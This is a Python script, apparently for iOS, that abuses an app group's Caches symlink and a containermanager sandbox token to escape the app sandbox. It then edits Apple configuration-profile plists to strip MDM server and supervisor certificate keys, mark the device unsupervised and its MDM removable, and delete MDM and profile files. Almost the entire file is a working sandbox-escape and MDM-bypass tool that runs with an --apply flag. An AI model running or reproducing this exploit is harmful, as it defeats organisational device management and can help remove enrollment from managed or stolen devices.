#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# wqfiles_port.py — auto detect AppGroup + MDM cleaner (Swift-style)
import os, sys, ctypes, shutil, plistlib, argparse

FLAGS = [("std", 0x0000008000000000), ("legacy", 0x0000008100000000)]

DEFAULT_GROUPS = [
    "group.AsheKube.a-Shell",
    "group.com.daothao.wrs2026",
    "group.libterm",
    "group.libtermbin",
]

BASE_MDM_PATH = (
    "/private/var/containers/Shared/SystemGroup/"
    "systemgroup.com.apple.configurationprofiles/Library/ConfigurationProfiles"
)
TRY_PATHS = [
    BASE_MDM_PATH,
    "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.configurationprofiles/Library",
    "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.configurationprofiles",
]

FILES_TO_DELETE = {
    "ClientTruth.plist",
    "ProfileTruth.plist",
    "MCProfileEvents.plist",
    "MCSettingsEvents.plist",
    "AppAccessibilityParameters.plist",
    "PayloadManifest.plist",
    "PayloadDependency.plist",
    "SharedDeviceConfiguration.plist",
    "MDM.plist",
    "MDMEvents.plist",
}

KEYS_TO_REMOVE = [
    "MDMServerUID",
    "SupervisorHostCertificates",
    "AnchorCertificates",
    "MDMProtocolVersion",
    "ConfigurationSource",
    "OrganizationName",
    "OrganizationEmail",
    "OrganizationPhone",
    "OrganizationAddress",
    "ConfigurationURL",
    "ConfigurationWebURL",
    "ProvisionalEnrollmentExpiry",
]

KEYS_TO_SET = {
    "AutoAdvanceSetup": True,
    "AllowPairing": True,
    "IsSupervised": False,
    "IsMDMUnremovable": 0,
    "IsMandatory": False,
    "IsMultiUser": False,
    "IsReturnToService": False,
    "AwaitDeviceConfigured": False,
    "PostSetupProfileWasInstalled": False,
}

_cm = _xpc = _sb = _libc = None
_APPGROUP = None
_CACHES = None
_GROUP_ID = None


def p(*a):
    print(*a, flush=True)


def _load_cm():
    global _cm, _xpc, _sb, _libc
    if _cm is not None:
        return
    _cm = ctypes.CDLL("/usr/lib/system/libsystem_containermanager.dylib")
    _xpc = ctypes.CDLL("/usr/lib/system/libxpc.dylib")
    _sb = ctypes.CDLL("/usr/lib/system/libsystem_sandbox.dylib")
    _libc = ctypes.CDLL("/usr/lib/libSystem.B.dylib")

    _cm.container_query_create.restype = ctypes.c_void_p
    _cm.container_query_create.argtypes = []
    _cm.container_query_set_class.restype = None
    _cm.container_query_set_class.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    _cm.container_query_set_group_identifiers.restype = None
    _cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
    _cm.container_query_operation_set_part.restype = None
    _cm.container_query_operation_set_part.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    _cm.container_query_operation_set_flags.restype = None
    _cm.container_query_operation_set_flags.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    _cm.container_query_get_single_result.restype = ctypes.c_void_p
    _cm.container_query_get_single_result.argtypes = [ctypes.c_void_p]
    _cm.container_query_free.restype = None
    _cm.container_query_free.argtypes = [ctypes.c_void_p]
    _cm.container_copy_sandbox_token.restype = ctypes.c_void_p
    _cm.container_copy_sandbox_token.argtypes = [ctypes.c_void_p]
    if hasattr(_cm, "container_copy_path"):
        _cm.container_copy_path.restype = ctypes.c_void_p
        _cm.container_copy_path.argtypes = [ctypes.c_void_p]

    _xpc.xpc_string_create.restype = ctypes.c_void_p
    _xpc.xpc_string_create.argtypes = [ctypes.c_char_p]

    _sb.sandbox_extension_consume.restype = ctypes.c_int64
    _sb.sandbox_extension_consume.argtypes = [ctypes.c_char_p]
    _sb.sandbox_extension_release.restype = ctypes.c_int
    _sb.sandbox_extension_release.argtypes = [ctypes.c_int64]

    _libc.free.restype = None
    _libc.free.argtypes = [ctypes.c_void_p]


def detect_appgroups():
    """Tự đọc entitlement com.apple.security.application-groups của app hiện tại."""
    groups = []
    try:
        CF = ctypes.CDLL("/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation")
        SEC = ctypes.CDLL("/System/Library/Frameworks/Security.framework/Security")

        CF.CFStringCreateWithCString.argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.c_uint32]
        CF.CFStringCreateWithCString.restype = ctypes.c_void_p
        CF.CFStringGetCString.argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.c_long, ctypes.c_uint32]
        CF.CFStringGetCString.restype = ctypes.c_bool
        CF.CFArrayGetCount.argtypes = [ctypes.c_void_p]
        CF.CFArrayGetCount.restype = ctypes.c_long
        CF.CFArrayGetValueAtIndex.argtypes = [ctypes.c_void_p, ctypes.c_long]
        CF.CFArrayGetValueAtIndex.restype = ctypes.c_void_p
        CF.CFGetTypeID.argtypes = [ctypes.c_void_p]
        CF.CFGetTypeID.restype = ctypes.c_ulong
        CF.CFArrayGetTypeID.restype = ctypes.c_ulong
        CF.CFRelease.argtypes = [ctypes.c_void_p]

        SEC.SecTaskCreateFromSelf.argtypes = [ctypes.c_void_p]
        SEC.SecTaskCreateFromSelf.restype = ctypes.c_void_p
        SEC.SecTaskCopyValueForEntitlement.argtypes = [
            ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p
        ]
        SEC.SecTaskCopyValueForEntitlement.restype = ctypes.c_void_p

        UTF8 = 0x08000100
        task = SEC.SecTaskCreateFromSelf(None)
        if not task:
            return groups

        key = CF.CFStringCreateWithCString(None, b"com.apple.security.application-groups", UTF8)
        val = SEC.SecTaskCopyValueForEntitlement(task, key, None)
        if val and CF.CFGetTypeID(val) == CF.CFArrayGetTypeID():
            n = CF.CFArrayGetCount(val)
            buf = ctypes.create_string_buffer(1024)
            for i in range(n):
                item = CF.CFArrayGetValueAtIndex(val, i)
                if CF.CFStringGetCString(item, buf, 1024, UTF8):
                    g = buf.value.decode("utf-8", "replace")
                    if g:
                        groups.append(g)
            CF.CFRelease(val)
        CF.CFRelease(key)
        CF.CFRelease(task)
    except Exception as e:
        p(f"[!] detect_appgroups lỗi: {e}")
    return groups


def _copy_tok(r):
    ptr = _cm.container_copy_sandbox_token(r)
    if not ptr:
        return None
    try:
        return ctypes.string_at(ptr)
    finally:
        _libc.free(ptr)


def _copy_path(r):
    if not hasattr(_cm, "container_copy_path"):
        return None
    ptr = _cm.container_copy_path(r)
    if not ptr:
        return None
    try:
        return ctypes.string_at(ptr)
    finally:
        _libc.free(ptr)


def resolve_group_container(gid):
    """Trả về path container của AppGroup gid, hoặc None."""
    _load_cm()
    for fl in (0x0000008000000000, 0x0000008100000000, 0):
        q = _cm.container_query_create()
        if not q:
            continue
        ident = _xpc.xpc_string_create(gid.encode())
        if not ident:
            _cm.container_query_free(q)
            continue
        try:
            _cm.container_query_set_class(q, 7)
            _cm.container_query_set_group_identifiers(q, ident)
            _cm.container_query_operation_set_part(q, 3)
            _cm.container_query_operation_set_flags(q, fl)
            r = _cm.container_query_get_single_result(q)
            if r:
                pth = _copy_path(r)
                if pth:
                    path = pth.decode()
                    if path.startswith("/var/"):
                        path = "/private" + path
                    return path
        finally:
            _cm.container_query_free(q)
    return None


def _cleanup_caches(caches):
    try:
        if os.path.islink(caches) or os.path.isfile(caches):
            os.unlink(caches)
        elif os.path.isdir(caches):
            shutil.rmtree(caches)
        os.makedirs(caches, exist_ok=True)
    except OSError:
        pass


def grant_with_group(path, gid):
    """Thử grant path với một AppGroup gid."""
    global _APPGROUP, _CACHES, _GROUP_ID
    _load_cm()
    appgroup = resolve_group_container(gid)
    if not appgroup:
        return None
    caches = f"{appgroup}/Library/Caches"
    path = os.path.abspath(path)
    if path.startswith("/var/"):
        path = "/private" + path

    for _name, fl in FLAGS:
        try:
            _cleanup_caches(caches)
            os.unlink(caches) if os.path.islink(caches) or os.path.isfile(caches) else None
            if os.path.isdir(caches):
                shutil.rmtree(caches)
            os.symlink(path, caches)
        except OSError:
            continue

        q = _cm.container_query_create()
        if not q:
            _cleanup_caches(caches)
            continue
        ident = _xpc.xpc_string_create(gid.encode())
        if not ident:
            _cm.container_query_free(q)
            _cleanup_caches(caches)
            continue
        try:
            _cm.container_query_set_class(q, 7)
            _cm.container_query_set_group_identifiers(q, ident)
            _cm.container_query_operation_set_part(q, 3)
            _cm.container_query_operation_set_flags(q, fl)
            r = _cm.container_query_get_single_result(q)
            if not r:
                continue
            tok = _copy_tok(r)
            if not tok:
                continue
            h = _sb.sandbox_extension_consume(tok)
            if h < 0:
                continue
            try:
                fd = os.open(path, os.O_RDONLY)
                os.close(fd)
                _APPGROUP = appgroup
                _CACHES = caches
                _GROUP_ID = gid
                return h
            except OSError:
                _sb.sandbox_extension_release(h)
                continue
        finally:
            _cm.container_query_free(q)
            _cleanup_caches(caches)
    return None


def grant(path, candidates):
    order = []
    if _GROUP_ID:
        order.append(_GROUP_ID)
    for g in candidates:
        if g not in order:
            order.append(g)
    for gid in order:
        h = grant_with_group(path, gid)
        if h is not None:
            return h
    return None


def release(h):
    if h and h >= 0:
        _sb.sandbox_extension_release(h)


def grant_first_available(candidates):
    for path in TRY_PATHS:
        h = grant(path, candidates)
        if h is not None:
            return h, path
    return None, None


def modify_plist(path, candidates, dry_run=False):
    parent = os.path.dirname(path)
    h = grant(parent, candidates)
    if h is None:
        p(f"[!] modify: không grant được {parent}")
        return False
    try:
        if not os.path.exists(path):
            p(f"[=] modify: không tồn tại {path}")
            return False
        with open(path, "rb") as f:
            data = f.read()
        plist = plistlib.loads(data)
        if not isinstance(plist, dict):
            p(f"[!] plist không phải dict: {path}")
            return False

        removed = [k for k in KEYS_TO_REMOVE if k in plist]
        for k in KEYS_TO_REMOVE:
            plist.pop(k, None)
        for k, v in KEYS_TO_SET.items():
            plist[k] = v

        out = plistlib.dumps(plist, fmt=plistlib.FMT_BINARY)
        p(f"[+] Sửa {os.path.basename(path)}: {len(data)} -> {len(out)} B")
        p(f"    removed: {removed}")
        p(f"    set    : {KEYS_TO_SET}")
        p(f"    keys   : {sorted(plist.keys())}")

        if dry_run:
            p("    [DRY-RUN] chưa ghi")
            return True

        tmp = path + f".tmp.{os.getpid()}"
        with open(tmp, "wb") as f:
            f.write(out)
            try:
                f.flush()
                os.fsync(f.fileno())
            except OSError:
                pass
        os.replace(tmp, path)
        p(f"    [WROTE] {path}")
        return True
    except Exception as e:
        p(f"[!] modify lỗi {path}: {e}")
        return False
    finally:
        release(h)


def remove_junk_and_stubs(mdm_url, candidates, dry_run=False):
    h = grant(mdm_url, candidates)
    if h is None:
        p(f"[!] không grant được {mdm_url}")
        return
    try:
        items = sorted(os.listdir(mdm_url))
        deleted, kept = [], []
        for name in items:
            fp = os.path.join(mdm_url, name)
            match = (name in FILES_TO_DELETE
                     or name.endswith(".stub")
                     or name == "Payload")
            if match:
                if dry_run:
                    p(f"[-] (DRY) sẽ xóa: {name}")
                    deleted.append(name)
                    continue
                try:
                    if os.path.isdir(fp) and not os.path.islink(fp):
                        shutil.rmtree(fp)
                    else:
                        os.unlink(fp)
                    p(f"[-] Đã xóa: {name}")
                    deleted.append(name)
                except OSError as e:
                    p(f"[!] xóa fail {name}: {e}")
            else:
                kept.append(name)
                p(f"[=] Giữ nguyên: {name}")
        p(f"\nTổng kết xóa: deleted={len(deleted)}, kept={len(kept)}")
    finally:
        release(h)


def main():
    ap = argparse.ArgumentParser(prog="wqfiles_port.py")
    ap.add_argument("--group-id", action="append", default=[],
                    help="AppGroup ưu tiên (lặp được)")
    ap.add_argument("--dry-run", action="store_true")
    ap.add_argument("--apply", action="store_true")
    args = ap.parse_args()

    detected = detect_appgroups()
    p("=== wqfiles_port.py (auto AppGroup) ===")
    p(f"detected groups: {detected}")

    candidates = []
    for g in args.group_id + detected + DEFAULT_GROUPS:
        if g and g not in candidates:
            candidates.append(g)
    p(f"group candidates: {candidates}")

    h, base = grant_first_available(candidates)
    if h is None or base is None:
        p("[FAIL] Không grant được sandbox cho bất kỳ group nào.")
        sys.exit(1)
    p(f"[+] Grant OK: group={_GROUP_ID} appgroup={_APPGROUP} base={base}")
    release(h)

    dry = args.dry_run or not args.apply

    p(f"\n[STEP 1] CloudConfigurationDetails.plist {'(DRY)' if dry else ''}")
    modify_plist(os.path.join(BASE_MDM_PATH, "CloudConfigurationDetails.plist"),
                 candidates, dry_run=dry)

    p(f"\n[STEP 2] CloudConfigurationSetAsideDetails.plist {'(DRY)' if dry else ''}")
    modify_plist(os.path.join(BASE_MDM_PATH, "CloudConfigurationSetAsideDetails.plist"),
                 candidates, dry_run=dry)

    p(f"\n[STEP 3] Xóa junk/stubs top-level {'(DRY)' if dry else ''}")
    remove_junk_and_stubs(BASE_MDM_PATH, candidates, dry_run=dry)

    if dry:
        p("\n[*] Chưa ghi/xóa gì. Chạy lại với --apply để thực hiện.")
    p("\n=== done ===")


if __name__ == "__main__":
    main()